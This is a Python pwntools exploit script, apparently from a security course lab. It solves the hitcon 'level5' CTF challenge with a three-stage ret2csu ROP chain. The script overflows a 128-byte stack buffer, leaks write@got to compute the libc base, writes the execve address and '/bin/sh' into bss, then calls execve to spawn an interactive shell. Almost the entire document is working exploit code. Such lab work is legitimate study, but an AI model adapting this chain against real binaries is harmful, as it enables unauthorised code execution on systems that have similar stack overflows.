#!/usr/bin/env python3
"""
实验 2A - 中级 ROP：ret2csu / hitcon level5（4 页报告对应题目）
题目源码见 bin/level5.c：read(0, buf[128], 512) 栈溢出。
保护：amd64 / Partial RELRO / No canary / NX / No PIE(0x400000)

三阶段：
1) ret2csu 调用 write(1, write@got, 8) 泄露 write 实际地址，回到 main；
2) ret2csu 调用 read(0, bss, 16) 写入 execve 地址与 "/bin/sh"，回到 main；
3) ret2csu 调用 bss 中的 execve("/bin/sh", 0, 0) 拿 shell。

csu 前段 0x400600: mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
csu 后段 0x40061a: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
调用后需保证 rbx+1 == rbp（取 rbx=0, rbp=1）以跳过循环。
libc 路径默认用题目仓库自带的 bin/libc.so.6，可用 LIBC_AMD64 覆盖。
"""
from pwn import *
from common import binary, libc_amd64

context.arch = "amd64"
context.os = "linux"
context.log_level = "info"

CSU_FRONT = 0x400600
CSU_END = 0x40061A
FAKE_EBP = b"B" * 8
LIBC_PATH = libc_amd64()


def main():
    elf = ELF(binary("level5"), checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    io = process(elf.path)

    write_got = elf.got["write"]
    read_got = elf.got["read"]
    main_addr = elf.symbols["main"]
    bss_base = elf.bss()
    log.info("write@got=%#x read@got=%#x main=%#x bss=%#x",
             write_got, read_got, main_addr, bss_base)

    def csu(rbx, rbp, r12, r13, r14, r15, last):
        # 128 字节 buf + 8 字节 fake ebp 后接管返回地址
        payload = b"a" * 0x80 + FAKE_EBP
        payload += p64(CSU_END)
        payload += p64(rbx) + p64(rbp) + p64(r12)
        payload += p64(r13) + p64(r14) + p64(r15)
        payload += p64(CSU_FRONT)
        payload += b"a" * 0x38  # csu 调用后恢复现场的 6 个 pop + add rsp,8
        payload += p64(last)
        io.send(payload)
        time.sleep(0.5)

    # 阶段 1：泄露 write 实际地址
    io.recvuntil(b"Hello, World\n")
    csu(0, 1, write_got, 8, write_got, 1, main_addr)
    write_addr = u64(io.recv(8))
    libc_base = write_addr - libc.symbols["write"]
    execve_addr = libc_base + libc.symbols["execve"]
    log.success("write    = %#x", write_addr)
    log.success("libcbase = %#x", libc_base)
    log.success("execve   = %#x", execve_addr)

    # 阶段 2：向 bss 写 execve 地址和 "/bin/sh"
    io.recvuntil(b"Hello, World\n")
    csu(0, 1, read_got, 16, bss_base, 0, main_addr)
    io.send(p64(execve_addr) + b"/bin/sh\x00")

    # 阶段 3：执行 execve("/bin/sh", 0, 0)
    io.recvuntil(b"Hello, World\n")
    csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)
    io.interactive()


if __name__ == "__main__":
    main()
